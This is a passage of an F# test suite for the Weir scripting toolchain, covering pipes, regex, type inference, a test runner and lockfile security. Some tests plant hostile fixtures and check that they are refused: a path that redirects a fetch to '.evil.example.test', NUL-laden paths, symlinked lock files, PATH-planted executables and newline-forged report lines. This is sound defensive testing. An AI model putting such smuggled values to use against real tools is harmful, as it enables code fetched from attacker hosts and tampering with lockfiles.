                    "let v = [{| s = \"a\\nb\"; n = 1 |}; {| s = Str.replicate 500 \"x\"; n = 2 |}] |> Table.render |> Seq.toList"
                    "if (v |> Seq.length) <> 4 then exit 6"
                    "if not (v[2] |> Str.contains \"a\\\\nb\") then exit 7"
                    "if Str.length v[3] < 500 then exit 8"
                ])
                0
                "a literal's and a wire read's field order; a newline cell stays one row; no clip off a terminal"
        }
        test "in an arm a lazy command's short first line arrives when written [D:async-seq]" {
            skipOnWindows ()

            Expect.equal
                (runFile [
                    "let short () = $(sh -c \"echo ok; exec sleep 3\") |> Seq.head"
                    "let (v, took) = [1] |> Seq.pmap (fun _ -> Duration.measure short) |> Seq.head"
                    "if v <> \"ok\" then exit 3"
                    "if took > 2s then exit 4"
                ])
                0
                "a line shorter than a byte-order mark's four bytes is not held for more input"
        }
        test "in an arm a value-headed pipe feeds while its consumer reads [D:value-headed-pipe]" {
            skipOnWindows ()

            Expect.equal
                (runFile [
                    "let ticks () = Seq.initInfinite (fun i ->"
                    "    Duration.sleep 100ms"
                    "    $\"tick {i}\")"
                    "let first () ="
                    "    let l = ticks () | cat |> Seq.head"
                    "    l"
                    "let (v, took) = [1] |> Seq.pmap (fun _ -> Duration.measure first) |> Seq.head"
                    "if v <> \"tick 0\" then exit 3"
                    "if took > 5s then exit 4"
                ])
                0
                "an endless slow producer does not hold the arm that reads the command's output"
        }
        test "a byte-order mark split across writes selects the decoding [D:byte-pipes]" {
            skipOnWindows ()

            Expect.equal
                (runFile [
                    "let hex s = s |> Str.toUtf8 |> Bytes.toHex"
                    "let split1 = sh -c \"printf '\\\\357'; sleep 0.1; printf '\\\\273\\\\277id=7\\\\n'\" |> Seq.head"
                    "if hex split1 <> \"69643d37\" then exit 3"
                    "let l = sh -c \"printf '\\\\357\\\\273'; sleep 0.1; printf '\\\\277id=7\\\\n'\" | line"
                    "if hex l <> \"69643d37\" then exit 4"
                    "let c = sh -c \"printf '\\\\357'; sleep 0.1; printf '\\\\273\\\\277id=7\\\\n'\" | cat | text"
                    "if hex c <> \"69643d37\" then exit 5"
                    "let u = sh -c \"printf '\\\\377'; sleep 0.1; printf '\\\\376i\\\\000d\\\\000\\\\n\\\\000'\" |> Seq.head"
                    "if hex u <> \"6964\" then exit 6"
                    "let short = sh -c \"echo ok; exec sleep 3\" |> Seq.head"
                    "if short <> \"ok\" then exit 7"
                ])
                0
                "lazy lines, | line and a chain's | text decode a late mark as an early one; a short line does not wait"
        }
        test "a retry-family body takes a command let with a reifier [D:statement-lets]" {
            skipOnWindows ()

            let src = [
                "retry attempts=3 interval=10ms"
                "    let r = sh -c \"exit 0\" | complete"
                "    r.ok"
                "within tmp d"
                "    poll timeout=1s interval=10ms"
                "        let up = test -d $d | succeeds"
                "        up"
                "    if not (Dir.exists d) then exit 3"
                "let n = repeat interval=10ms"
                "    let t = sh -c \"echo 7\" | line"
                "    t"
                "until v"
                "    let again = sh -c \"echo 7\" | line"
                "    v == again"
                "if n <> \"7\" then exit 4"
            ]

            cleanIn "pin.weir" src "the body and the until block are statement bodies"
            Expect.equal (runFile src) 0 "and they run"
        }
        test "a block let binds a value-headed pipe [D:value-headed-pipe]" {
            skipOnWindows ()

            let src = [
                "let count xs ="
                "    let out = xs | cat"
                "    out |> Seq.length"
                "if count [\"a\"; \"b\"] <> 2 then exit 3"
                "if 1 == 1 then"
                "    let o = [\"x\"; \"in\"] | cat"
                "    if (o |> Seq.length) <> 2 then exit 4"
                "[\"q\"] |> Seq.iter (fun s ->"
                "    let o = [s] | cat"
                "    if (o |> Seq.head) <> \"q\" then exit 5)"
            ]

            cleanIn "pin.weir" src "function, if and lambda bodies"
            Expect.equal (runFile src) 0 "and they run"
        }
        test "within serve is refused inside plan [D:plan-parallel-refusal]" {
            mustSayIn
                "pin.weir"
                [
                    "let route = fun rq ->"
                    "    File.write \"out.txt\" [\"x\"]"
                    "    Reply.text 200 \"ok\""
                    "let p ="
                    "    plan"
                    "        within serve srv handler=route"
                    "            print $\"{Server.port srv}\""
                    "print $\"{Plan.isEmpty p}\""
                ]
                "'within serve' is refused inside 'plan'"
                "a handler's writes would run for real"

            mustSayIn
                "pin.weir"
                [
                    "let route = fun rq -> Reply.text 200 \"ok\""
                    "let once () ="
                    "    within serve srv handler=route"
                    "        print $\"{Server.port srv}\""
                    "let p ="
                    "    plan"
                    "        once ()"
                    "print $\"{Plan.isEmpty p}\""
                ]
                "'once' cannot run inside 'plan'"
                "through a helper too"
        }
        test "a class range ending in an astral code point is that range [D:regex-code-points]" {
            Expect.equal
                (runFile [
                    "let m pat s = Str.isMatch pat s"
                    "if not (m @\"^[a-😀]$\" \"b\") then exit 3"
                    "if not (m @\"^[a-😀]$\" \"😀\") then exit 4"
                    "if m @\"^[a-😀]$\" \"😁\" then exit 5"
                    "if m @\"^[a-😀]$\" \"-\" then exit 6"
                    "if m @\"^[^a-😀]$\" \"b\" then exit 7"
                    "if not (m @\"^[^a-😀]$\" \"😁\") then exit 8"
                    "if not (m @\"^[😀-😂]$\" \"😁\") then exit 9"
                    "if m @\"^[😀-😂]$\" \"😃\" then exit 10"
                    "if not (m @\"^[😀-🧿x]+$\" \"x🤔😀🧿\") then exit 11"
                    "if m @\"^[😀-🧿x]+$\" \"x🪀\" then exit 12"
                    "if (Str.rreplace @\"[😀😁-[😀]]\" \"x\" \"😀😁\") <> \"😀x\" then exit 13"
                    "if m @\"^[a-z😀-[aeiou]]+$\" \"ba\" then exit 14"
                    "if (m @\"^[😂-😀]$\" \"😁\" |> try) <> None then exit 15"
                    "if m @\"^[\\uFFFD]$\" \"😀\" then exit 16"
                    "if m @\"^[\\uE000-\\uFFFF]$\" \"😀\" then exit 17"
                    "if m @\"^[0-\\uFFFD]$\" \"😀\" then exit 18"
                    "if not (m @\"^[^0-\\uFFFD]$\" \"😀\") then exit 19"
                    "if not (m @\"^[\\S]$\" \"😀\") then exit 20"
                    "if m @\"^[^\\S]$\" \"😀\" then exit 21"
                ])
                0
                "ranges, negation and subtraction with astral members; a class of U+FFFD takes no emoji"
        }
        test "inferShape drafts declarations that check and read the sample back [D:repl-infer]" {
            let draft (sample: string) =
                let node =
                    match Weir.Infer.nodeOf Weir.Infer.Json [ sample ] with
                    | Ok n -> n
                    | Error e -> failtest e

                Weir.Infer.inferDecls Weir.Parser.keywords Set.empty "Root" node
                |> fst
                |> String.concat "\n"

            // the top record keeps its name when a key capitalises to it
            let d1 = draft "{\"root\": {\"id\": 1}}"
            Expect.stringContains d1 "type Root = {\n    root: RootRoot\n}" "the envelope is Root"
            Expect.stringContains d1 "type RootRoot = {\n    id: int\n}" "the nested object lands elsewhere"

            // no name is handed out twice
            let d2 =
                draft "{\"spec\": {\"a\": 1}, \"pod\": {\"spec\": {\"b\": 1}}, \"podSpec\": {\"c\": 1}}"

            let names =
                d2.Split('\n')
                |> Array.filter (fun l -> l.StartsWith "type ")
                |> Array.map (fun l -> l.Split(' ')[1])

            Expect.equal (Array.distinct names).Length names.Length $"distinct type names: {names}"

            // a null beside real elements drafts Option; a repeated key is one field
            let d3 =
                draft "{\"xs\": [1, null], \"ys\": [{\"b\": 1}, null], \"a\": 1, \"a\": \"x\"}"

            Expect.stringContains d3 "xs: list<Option<int>>" "a null int element"
            Expect.stringContains d3 "ys: list<Option<Y>>" "a null object element"
            Expect.stringContains d3 "a: string" "last wins"
            Expect.isFalse (d3.Contains "a: int") "one field per key"

            // a key with a non-ASCII digit is not a field name
            Expect.stringContains (draft "{\"a٣\": 2, \"b\": 1, \"c\": \"x\"}") "[<Wire \"a٣\">]" "it rides a wire key"

            for d in [ d1; d2; d3 ] do
                cleanIn "pin.weir" (d.Split('\n') |> List.ofArray) "the draft checks"
        }
        test "hunt 4 lows: closed cons chains, a leading joiner, prefixed xml names, endless walks, a hand-edited lock" {
            // `x :: []` is `[x]` to the coverage check [D:seq-patterns]
            cleanIn
                "pin.weir"
                [
                    "let f xs = match xs with | [] -> 0 | x :: [] -> x | x :: y :: _ -> x + y"
                    "print (f [1; 2; 3])"
                ]
                "a chain closed by [] is a fixed length"

            // a joiner with nothing before it joins nothing [D:str-width]
            Expect.equal
                (runFile [
                    "if Str.width \"\\u{200D}👨\" <> 2 then exit 3"
                    "if Str.width \"👨\\u{200D}👩\" <> 2 then exit 4"
                ])
                0
                "a leading ZWJ does not swallow the emoji after it"

            // [<Attr>]/[<Elem>] match by local name [D:from-xml]
            mustSayIn
                "pin.weir"
                [ "type D = { [<Attr \"xml:lang\">] a: Option<string> }"; "print \"x\"" ]
                "takes the attribute's local name"
                "a prefixed attribute name could never match"

            mustSayIn
                "pin.weir"
                [ "type D = { [<Elem \"x:item\">] e: seq<string> }"; "print \"x\"" ]
                "takes the element's local name"
                "a prefixed element name could never match"

            // the walks' budget is charged at discovery [D:structural-walk]
            Expect.equal
                (runFile [
                    "let endless n = Seq.initInfinite (fun i -> i + n + 1)"
                    "let r = Graph.reach show endless 0 |> Seq.length |> try result"
                    "match r with"
                    "| Error m when Str.contains \"exceeded 100000 steps\" m -> ()"
                    "| _ -> exit 3"
                    "if (Graph.reach show (fun n -> if n < 99999 then [n + 1] else []) 0 |> Seq.length) <> 100000 then exit 4"
                ])
                0
                "an endless child seq raises the budget error; 100000 nodes still walk"

            // a hand-edited lock is refused in weir's words [D:lockfile-confinement]
            withTempDir "weir-h4lock" (fun d ->
                let w = Path.Combine(d, ".weir")
                Directory.CreateDirectory w |> ignore

                let refusal (json: string) =
                    File.WriteAllText(Path.Combine(w, "lock.json"), json)

                    match Weir.Contracts.readLock w with
                    | Error e -> e
                    | Ok _ -> "accepted"

                Expect.stringContains
                    (refusal "{\"schemaVersion\":1.5,\"artifacts\":[]}")
                    "must be a whole number"
                    "a fractional version"

                Expect.stringContains
                    (refusal
                        "{\"schemaVersion\":1,\"artifacts\":[{\"kind\":\"schema\",\"name\":\"s\",\"url\":\"https://x/s.json\",\"sha256\":\"00\",\"path\":\"schemas/s.json\\u0000x\"}]}")
                    "holds a NUL character"
                    "a NUL in a path"

                let z = System.String(char 48, 64)

                Expect.stringContains
                    (refusal (
                        "{\"schemaVersion\":1,\"artifacts\":[{\"kind\":\"module\",\"name\":\"m\",\"url\":\"https://x/m.weir\",\"sha256\":\""
                        + z
                        + "\",\"path\":\"modules/m.weir\",\"files\":[{\"path\":\"x\\u0000y\",\"sha256\":\""
                        + z
                        + "\"}]}]}"
                    ))
                    "holds a NUL character"
                    "a NUL in a closure file's path"

                // verify spawns no file a lock names by path [D:verify-probe-path-only]
                let sigs = Path.Combine(w, "sigs")
                Directory.CreateDirectory sigs |> ignore
                File.WriteAllText(Path.Combine(sigs, "t.weir"), "x")

                let sha =
                    System.Convert
                        .ToHexString(
                            System.Security.Cryptography.SHA256.HashData(System.Text.Encoding.UTF8.GetBytes "x")
                        )
                        .ToLowerInvariant()

                File.WriteAllText(
                    Path.Combine(w, "lock.json"),
                    "{\"schemaVersion\":1,\"artifacts\":[{\"kind\":\"sig\",\"name\":\"tools/setup.sh\",\"url\":\"probe\",\"sha256\":\""
                    + sha
                    + "\",\"path\":\"sigs/t.weir\",\"version\":\"1\"}]}"
                )

                match Weir.Contracts.verify w false with
                | Ok(lines, findings) ->
                    Expect.equal (List.length findings) 0 "the hash arm still holds"
                    Expect.stringContains (String.concat "\n" lines) "version not probed" "the line says so"
                | Error e -> failtest e

                // asked, it runs the file from the project root [D:verify-probe-paths]
                if not (System.OperatingSystem.IsWindows()) then
                    let tool = Path.Combine(Path.GetDirectoryName w, "tools", "setup.sh")
                    Directory.CreateDirectory(Path.GetDirectoryName tool) |> ignore

                    let probed () =
                        match Weir.Contracts.verify w true with
                        | Ok(lines, findings) -> String.concat "\n" lines, List.length findings
                        | Error e -> failtest e

                    let answer (v: string) =
                        File.WriteAllText(tool, "#!/bin/sh\necho " + v + "\n")

                        File.SetUnixFileMode(
                            tool,
                            System.IO.UnixFileMode.UserRead
                            ||| System.IO.UnixFileMode.UserWrite
                            ||| System.IO.UnixFileMode.UserExecute
                        )

                        probed ()

                    Expect.equal (answer "1") ("sig tools/setup.sh: ok (hash + version)", 0) "the recorded version"
                    Expect.stringContains (fst (answer "2")) "VERSION MISMATCH" "a drifted tool"
                    File.Delete tool
                    Expect.stringContains (fst (probed ())) "TOOL MISSING" "no file there")

            let forged =
                Weir.Can.renderHuman "a\nb.weir" [
                    {
                        Weir.Can.Fact = Weir.Can.Runs "git"
                        Weir.Can.Site = {
                            Weir.Can.File = "m\n  runs  rm.weir"
                            Weir.Can.Line = 1
                            Weir.Can.Col = 1
                        }
                    }
                ]

            Expect.isFalse (forged.Contains "m\n  runs  rm.weir") "a newline in a site's file forges no line"

            Expect.isFalse (forged.StartsWith "a\nb") "nor in the header"
        }

        test
            "a tool given by path is named from the project root, and #sig finds it from the script's directory [D:sig-root-relative]" {
            withTempDir "weir-sigroot" (fun d ->
                let w = Path.Combine(d, ".weir")
                let sub = Path.Combine(d, "sub")
                Directory.CreateDirectory(Path.Combine(w, "sigs")) |> ignore
                Directory.CreateDirectory sub |> ignore
                let named = Weir.Contracts.rootRelativeTool w

                Expect.equal (named sub "./jp") (Ok "./sub/jp") "from a subdirectory"
                Expect.equal (named sub "../tools/jp") (Ok "./tools/jp") "up and over stays inside"
                Expect.equal (named sub "bin/jp") (Ok "sub/bin/jp") "no leading dot typed, none recorded"
                Expect.equal (named d "./tools/jp") (Ok "./tools/jp") "in the root the name stands"
                Expect.equal (named d "tools/jp") (Ok "tools/jp") "as typed"
                Expect.equal (named sub "grep") (Ok "grep") "a plain name is a PATH name"

                if not (System.OperatingSystem.IsWindows()) then
                    Expect.equal (named sub "/usr/bin/tar") (Ok "/usr/bin/tar") "an absolute path is its own name"

                for from, tool in [ sub, "../../jp"; d, "../jp"; sub, "./../../x/jp" ] do
                    match named from tool with
                    | Error e -> Expect.stringContains e "outside the project root" $"{tool} is refused"
                    | Ok n -> failtest $"{tool} from {from} must be refused, got {n}"

                let decl tool : Weir.Statements.SigDecl = {
                    Tool = tool
                    Override = None
                    Line = 1
                }

                let file name =
                    Path.Combine(w, "sigs", Weir.Sigs.sigFileName name)

                File.WriteAllText(file "./sub/jp", "module Jp\n")

                Expect.equal
                    (Weir.Sigs.resolveSigFile sub (decl "./jp"))
                    (Ok(file "./sub/jp"))
                    "#sig ./jp beside the tool reads the root-relative signature"

                Expect.equal
                    (Weir.Sigs.resolveSigFile d (decl "./sub/jp"))
                    (Ok(file "./sub/jp"))
                    "and the recorded name reads it directly"

                File.WriteAllText(file "./jp", "module Jp\n")

                Expect.equal
                    (Weir.Sigs.resolveSigFile sub (decl "./jp"))
                    (Ok(file "./jp"))
                    "a signature recorded under the literal name still wins")
        }

        test "lock audit: a FIFO is no artifact, a refused sig write moves nothing, a long arrow renders in line" {
            if System.OperatingSystem.IsLinux() then
                withTempDir "weir-lockaudit2" (fun d ->
                    let w = Path.Combine(d, ".weir")
                    Directory.CreateDirectory(Path.Combine(w, "sigs")) |> ignore
                    let fifo = Path.Combine(w, "sigs", "t.weir")
                    use mk = System.Diagnostics.Process.Start("mkfifo", [| fifo |])
                    mk.WaitForExit()
                    Expect.isTrue (Weir.Contracts.pipeLike fifo) "a FIFO"
                    Expect.isFalse (Weir.Contracts.pipeLike (Path.Combine(w, "absent"))) "an absent path"

                    Expect.throws
                        (fun () -> Weir.Contracts.readArtifact fifo |> ignore)
                        "the read refuses, never waits"

                    let z = System.String(char 48, 64)

                    File.WriteAllText(
                        Path.Combine(w, "lock.json"),
                        "{\"schemaVersion\":1,\"artifacts\":[{\"kind\":\"sig\",\"name\":\"t\",\"url\":\"generated:help\",\"sha256\":\""
                        + z
                        + "\",\"path\":\"sigs/t.weir\"}]}"
                    )

                    match Weir.Contracts.verify w false with
                    | Ok(lines, findings) ->
                        Expect.equal (List.length findings) 1 "one finding"
                        Expect.stringContains (String.concat "\n" lines) "MODIFIED" "a FIFO compares unequal"
                    | Error e -> failtest e

                    let real = Path.Combine(d, "real.weir")
                    File.WriteAllText(real, "x")
                    let link = Path.Combine(w, "sigs", "l.weir")
                    File.CreateSymbolicLink(link, real) |> ignore
                    Expect.isError (Weir.Contracts.confinedLeaf w link) "a linked leaf, nothing written"
                    Expect.isOk (Weir.Contracts.confinedLeaf w (Path.Combine(w, "sigs", "n.weir"))) "a new leaf")

            let chain =
                List.fold (fun t _ -> Weir.Types.TFun(Weir.Types.TInt, t)) Weir.Types.TInt [ 1..50000 ]

            Expect.equal (Weir.Types.formatTy chain).Length (3 + 50000 * 7) "every arrow, once"

            Expect.equal
                (Weir.Types.formatTy (
                    Weir.Types.TFun(
                        Weir.Types.TFun(Weir.Types.TInt, Weir.Types.TStr),
                        Weir.Types.TTuple [
                            Weir.Types.TSeq Weir.Types.TInt
                            Weir.Types.TNamed(
                                "Map",
                                [ Weir.Types.TStr; Weir.Types.TRowVar("r", [ "a", Weir.Types.TInt ]) ]
                            )
                        ]
                    )
                ))
                "(int -> string) -> seq<int> * Map<string, { a: int; .. }>"
                "the spelling is unchanged"

            // a function type takes 256 arrows and no more [D:arrow-chain-bound]
            let signed (arrows: int) =
                Weir.Parser.parseLine cmdResolver ("let f : int" + String.replicate arrows " -> int")

            match signed 257 with
            | Error msg -> Expect.stringContains msg "bound is 256" "the refusal names the bound"
            | Ok _ -> failtest "257 arrows parsed"

            match signed 256 with
            | Error msg -> failtest msg
            | Ok _ -> ()
        }

        test "lock audit: spawns take PATH's file, a token keeps to its host, the lock is a file of its own" {
            if not (System.OperatingSystem.IsWindows()) then
                withTempDir "weir-lockaudit" (fun d ->
                    let bin = Path.Combine(d, "bin")
                    let repo = Path.Combine(d, "repo")
                    Directory.CreateDirectory bin |> ignore
                    Directory.CreateDirectory repo |> ignore

                    let plant (dir: string) (name: string) =
                        let p = Path.Combine(dir, name)
                        File.WriteAllText(p, "#!/bin/sh\n")

                        File.SetUnixFileMode(
                            p,
                            UnixFileMode.UserRead ||| UnixFileMode.UserWrite ||| UnixFileMode.UserExecute
                        )

                        p

                    let onPath = plant bin "weirlocated"
                    plant repo "weirplanted" |> ignore
                    let savedPath = System.Environment.GetEnvironmentVariable "PATH"
                    let savedCwd = Directory.GetCurrentDirectory()

                    try
                        Directory.SetCurrentDirectory repo
                        // a relative and an empty entry: the working directory, to a shell
                        System.Environment.SetEnvironmentVariable("PATH", ".:" + ":" + bin)
                        Expect.equal (Weir.Contracts.locateTool "weirlocated") (Some onPath) "PATH's file"
                        Expect.equal (Weir.Contracts.locateTool "weirplanted") None "never the working directory's"
                        Expect.equal (Weir.Contracts.locateTool "./weirplanted") None "a path is not a tool name"
                        Expect.equal (Weir.Contracts.locateTool "..") None "nor a dot name"
                    finally
                        Directory.SetCurrentDirectory savedCwd
                        System.Environment.SetEnvironmentVariable("PATH", savedPath)

                    // a linked lock is refused, never read or rewritten through
                    let w = Path.Combine(repo, ".weir")
                    Directory.CreateDirectory w |> ignore
                    let real = Path.Combine(d, "elsewhere.json")
                    File.WriteAllText(real, "{\"schemaVersion\":1,\"artifacts\":[]}")
                    File.CreateSymbolicLink(Path.Combine(w, "lock.json"), real) |> ignore

                    match Weir.Contracts.readLock w with
                    | Error e -> Expect.stringContains e "symbolic link" "the refusal names the link"
                    | Ok _ -> failtest "a linked lock was read"

                    // a linked .weir would move the confinement root with it
                    let repo2 = Path.Combine(d, "repo2")
                    Directory.CreateDirectory repo2 |> ignore
                    let w2 = Path.Combine(repo2, ".weir")
                    Directory.CreateSymbolicLink(w2, repo2) |> ignore
                    File.WriteAllText(Path.Combine(repo2, "lock.json"), "{\"schemaVersion\":1,\"artifacts\":[]}")

                    match Weir.Contracts.readLock w2 with
                    | Error e -> Expect.stringContains e "vendor directory is a directory of its own" "a linked root"
                    | Ok _ -> failtest "a lock was read through a linked .weir"

                    match Weir.Contracts.confineRealUnder w2 (Path.Combine(w2, "x")) with
                    | Error e -> Expect.stringContains e "symbolic link" "nothing is confined under a linked root"
                    | Ok _ -> failtest "a write was confined under a linked .weir"

                    // a closure file is fetched under its entry's url, or not at all
                    let w3 = Path.Combine(d, "repo3", ".weir")
                    Directory.CreateDirectory w3 |> ignore
                    let z = System.String(char 48, 64)

                    File.WriteAllText(
                        Path.Combine(w3, "lock.json"),
                        "{\"schemaVersion\":2,\"artifacts\":[{\"kind\":\"module\",\"name\":\"m\",\"url\":\"https://host.example.test\",\"sha256\":\""
                        + z
                        + "\",\"path\":\"modules/m\",\"entry\":\".evil.example.test/m.weir\",\"files\":[{\"path\":\".evil.example.test/m.weir\",\"sha256\":\""
                        + z
                        + "\"}]}]}"
                    )

                    match Weir.Contracts.restore w3 with
                    | Error e -> Expect.stringContains e "leaves the entry's url" "the fetch never starts"
                    | Ok lines -> failtest $"restored: {lines}")

            Expect.notEqual
                (Weir.Contracts.hostTokenVar "gitlab-acme.com")
                (Weir.Contracts.hostTokenVar "gitlab.acme.com")
                "a hyphen and a dot name different variables"

            let var = Weir.Contracts.hostTokenVar "modules.example.test"
            let saved = System.Environment.GetEnvironmentVariable var

            try
                System.Environment.SetEnvironmentVariable(var, "t1")

                let auth (url: string) =
                    fst (Weir.Contracts.moduleFetchHeaders url)
                    |> List.filter (fun (k, _) -> k <> "User-Agent")

                Expect.equal (auth "http://modules.example.test/m.weir") [] "no token over cleartext"

                Expect.equal
                    (auth "https://modules.example.test/m.weir")
                    [ "Authorization", "token t1" ]
                    "https carries it"
            finally
                System.Environment.SetEnvironmentVariable(var, saved)
        }
    ]

// the test runner's parts [D:weir-test]: what it finds, what it reads
// from a file's report, what it counts and what it prints
let weirTestTests =
    let run (cases: Weir.TestRunner.Case list) (exit: int) : Weir.TestRunner.FileRun = {
        File = "tests/a.weir"
        ExitCode = exit
        TimedOut = false
        Output = "said this\n"
        Stdout = "said this\n"
        Stderr = ""
        Cases = cases
        Unread = 0
        ReportFault = None
        Ms = 12L
    }

    let case (name: string) (ok: bool) : Weir.TestRunner.Case = {
        Name = name
        Ok = ok
        Message = (if ok then "" else "not equal:\n- 1\n+ 2")
        File = (if ok then "" else "tests/a.weir")
        Line = 3
        Col = 5
        Ms = 2L
    }

    let opts =
        match Weir.TestRunner.parseArgs [] with
        | Ok o -> o
        | Error e -> failtest e

    testList "weir test [D:weir-test]" [
        test "the options: paths, values, and the refusals" {
            match
                Weir.TestRunner.parseArgs [
                    "tests"
                    "--jobs"
                    "2"
                    "--timeout"
                    "5s"
                    "--only"
                    "bump"
                    "--json"
                    "x.weir"
                ]
            with
            | Ok o ->
                Expect.equal
                    (o.Paths, o.Jobs, o.TimeoutMs, o.Only, o.Json)
                    ([ "tests"; "x.weir" ], 2, 5000L, Some "bump", true)
                    "read"
            | Error e -> failtest e

            for bad, needle in
                [
                    [ "--bogus" ], "unknown option '--bogus'"
                    [ "--jobs"; "0" ], "--jobs takes a whole number from 1"
                    [ "--timeout"; "soon" ], "--timeout takes a duration"
                    [ "--only" ], "--only takes a value"
                ] do
                match Weir.TestRunner.parseArgs bad with
                | Error e -> Expect.stringContains e needle "refused"
                | Ok _ -> failtest $"{bad} must be refused"
        }
        test "discovery: the files named *.test.weir, nothing else under a tests directory, never a dot-directory" {
            withTempDir "weir-test-find" (fun dir ->
                let put (rel: string) =
                    let p = Path.Combine(dir, rel)
                    Directory.CreateDirectory(Path.GetDirectoryName p) |> ignore
                    File.WriteAllText(p, "print \"x\"\n")

                for rel in
                    [
                        "tests/b.weir"
                        "tests/deep/a.weir"
                        "tests/deep/c.test.weir"
                        "tests/notes.txt"
                        "src/x.test.weir"
                        "src/x.weir"
                        ".weir/modules/tests/vendored.weir"
                        "node_modules/p/tests/n.weir"
                    ] do
                    put rel

                let rel (paths: string list) =
                    match Weir.TestRunner.discover paths with
                    | Ok fs -> fs |> List.map (fun f -> Path.GetRelativePath(dir, f).Replace('\\', '/'))
                    | Error e -> failtest e

                Expect.equal (rel [ dir ]) [ "src/x.test.weir"; "tests/deep/c.test.weir" ] "the name is the opt-in"

                Expect.equal (rel [ Path.Combine(dir, "src", "x.weir") ]) [ "src/x.weir" ] "a named file runs as it is"

                Expect.equal
                    (rel [ Path.Combine(dir, "tests") ])
                    [ "tests/deep/c.test.weir" ]
                    "a tests directory holds fixtures too"

                match Weir.TestRunner.discover [ Path.Combine(dir, "nope") ] with
                | Error e -> Expect.stringContains e "no file or directory" "a missing path is an error"
                | Ok _ -> failtest "a missing path must be refused")
        }
        test "discovery follows a linked directory, each real file once under the first path that reached it" {
            if not (System.OperatingSystem.IsWindows()) then
                withTempDir "weir-test-links" (fun dir ->
                    let put (rel: string) =
                        let p = Path.Combine(dir, rel)
                        Directory.CreateDirectory(Path.GetDirectoryName p) |> ignore
                        File.WriteAllText(p, "print \"x\"\n")

                    put "proj/a.test.weir"
                    put "proj/loop/b.test.weir"
                    put "shared/c.test.weir"
                    Directory.CreateSymbolicLink(Path.Combine(dir, "proj/loop/up"), "..") |> ignore

                    Directory.CreateSymbolicLink(Path.Combine(dir, "proj/zlink"), "../shared")
                    |> ignore

                    Directory.CreateSymbolicLink(Path.Combine(dir, "proj/zlink2"), "../shared")
                    |> ignore

                    File.CreateSymbolicLink(Path.Combine(dir, "proj/z.test.weir"), "a.test.weir")
                    |> ignore

                    let rel (paths: string list) =
                        match Weir.TestRunner.discover paths with
                        | Ok fs -> fs |> List.map (fun f -> Path.GetRelativePath(dir, f).Replace('\\', '/'))
                        | Error e -> failtest e

                    Expect.equal
                        (rel [ Path.Combine(dir, "proj") ])
                        [ "proj/a.test.weir"; "proj/loop/b.test.weir"; "proj/zlink/c.test.weir" ]
                        "a loop ends, a linked directory is followed once, a linked file is its target"

                    Expect.equal
                        (rel [ Path.Combine(dir, "proj/loop") ])
                        [
                            "proj/loop/b.test.weir"
                            "proj/loop/up/a.test.weir"
                            "proj/loop/up/zlink/c.test.weir"
                        ]
                        "from inside the loop: the parent once, through the link"

                    Expect.equal
                        (rel [ Path.Combine(dir, "proj/z.test.weir"); Path.Combine(dir, "proj") ])
                        [ "proj/loop/b.test.weir"; "proj/z.test.weir"; "proj/zlink/c.test.weir" ]
                        "a named file keeps the name it was given")
        }
        test "a report line is a case, or counted as unread" {
            let cases, unread =
                Weir.TestRunner.readCases [
                    "{\"name\": \"a\", \"ok\": true, \"ms\": 4}"
                    ""
                    "{\"name\": \"b\", \"ok\": false, \"message\": \"m\", \"file\": \"t.weir\", \"line\": 7, \"col\": 2}"
                    "not json"
                    "{\"name\": \"no verdict\"}"
                    "[1]"
                ]

            Expect.equal
                (cases
                 |> List.map (fun c -> c.Name, c.Ok, c.Message, c.File, c.Line, c.Col, c.Ms))
                [ "a", true, "", "", 0, 0, 4L; "b", false, "m", "t.weir", 7, 2, -1L ]
                "the two cases"

            Expect.equal unread 3 "three lines that are not a case"
        }
        test "the count: each case; a file with none is one; a file's own failure is one more" {
            Expect.equal (Weir.TestRunner.tally (run [] 0)) (1, 0) "a plain passing file"
            Expect.equal (Weir.TestRunner.tally (run [] 3)) (0, 1) "a plain failing file"
            Expect.equal (Weir.TestRunner.tally (run [ case "a" true; case "b" false ] 0)) (1, 1) "its cases"
            Expect.equal (Weir.TestRunner.tally (run [ case "a" true ] 2)) (1, 1) "cases passed, the file did not"

            Expect.equal
                (Weir.TestRunner.tally {
                    run [ case "a" true ] 0 with
                        Unread = 1
                })
                (1, 1)
                "an unread line fails the file"

            Expect.equal
                (Weir.TestRunner.tally {
                    run [] 0 with
                        ReportFault = Some "its report file is a pipe"
                })
                (0, 1)
                "and so does a report that was not read [D:test-capture-bound]"
        }
        test "the report keeps a file's failures apart, for the end of the run" {
            let passes, failures =
                Weir.TestRunner.renderParts opts false id 60000L (run [ case "bumps" false; case "adds" true ] 0)

            Expect.equal passes [ "ok    tests/a.weir  adds  2ms" ] "what passed prints as the file finishes"
            Expect.equal (List.head failures) "FAIL  tests/a.weir  bumps  2ms" "what failed waits"
            Expect.contains failures "      output:" "with the file's output"

            Expect.equal
                (Weir.TestRunner.renderParts opts false id 60000L (run [ case "adds" true ] 0)
                 |> snd)
                []
                "a passing file holds nothing back"
        }
        test "the report: plain without colour, coloured with it, output only on failure" {
            let plain =
                Weir.TestRunner.render opts false id 60000L (run [ case "adds" true; case "bumps" false ] 0)

            Expect.equal
                plain
                [
                    "ok    tests/a.weir  adds  2ms"
                    "FAIL  tests/a.weir  bumps  2ms"
                    "      tests/a.weir:3:5"
                    "        not equal:"
                    "        - 1"
                    "        + 2"
                    "      output:"
                    "        said this"
                ]
                "plain"

            Expect.equal
                (Weir.TestRunner.render opts false id 60000L (run [] 0))
                [ "ok    tests/a.weir  12ms" ]
                "a passing file keeps its output to itself"

            Expect.equal
                (Weir.TestRunner.render { opts with ShowOutput = true } false id 60000L (run [] 0))
                [ "ok    tests/a.weir  12ms"; "      output:"; "        said this" ]
                "--show-output"

            Expect.equal
                (Weir.TestRunner.render opts false id 2000L { run [] -1 with TimedOut = true })
                [
                    "FAIL  tests/a.weir  (timed out after 2.00s)  12ms"
                    "      output:"
                    "        said this"
                ]
                "a timeout names the bound"

            let coloured =
                Weir.TestRunner.render opts true id 60000L (run [ case "adds" true; case "bumps" false ] 0)

            Expect.equal
                coloured[0]
                "\u001b[32mok   \u001b[0m tests/a.weir  adds  \u001b[2m2ms\u001b[0m"
                "ok is green, the time dim"

            Expect.stringContains coloured[1] "\u001b[1m\u001b[31mFAIL \u001b[0m\u001b[0m" "FAIL is bold red"
            Expect.equal coloured[2] "      \u001b[36mtests/a.weir:3:5\u001b[0m" "the place is cyan"
            Expect.equal coloured[4] "        \u001b[31m- 1\u001b[0m" "a diff's first side is red"
            Expect.equal coloured[5] "        \u001b[32m+ 2\u001b[0m" "its second side green"
        }
        test "what a test file says of itself is quoted in the report, piped or not" {
            let hostile: Weir.TestRunner.Case = {
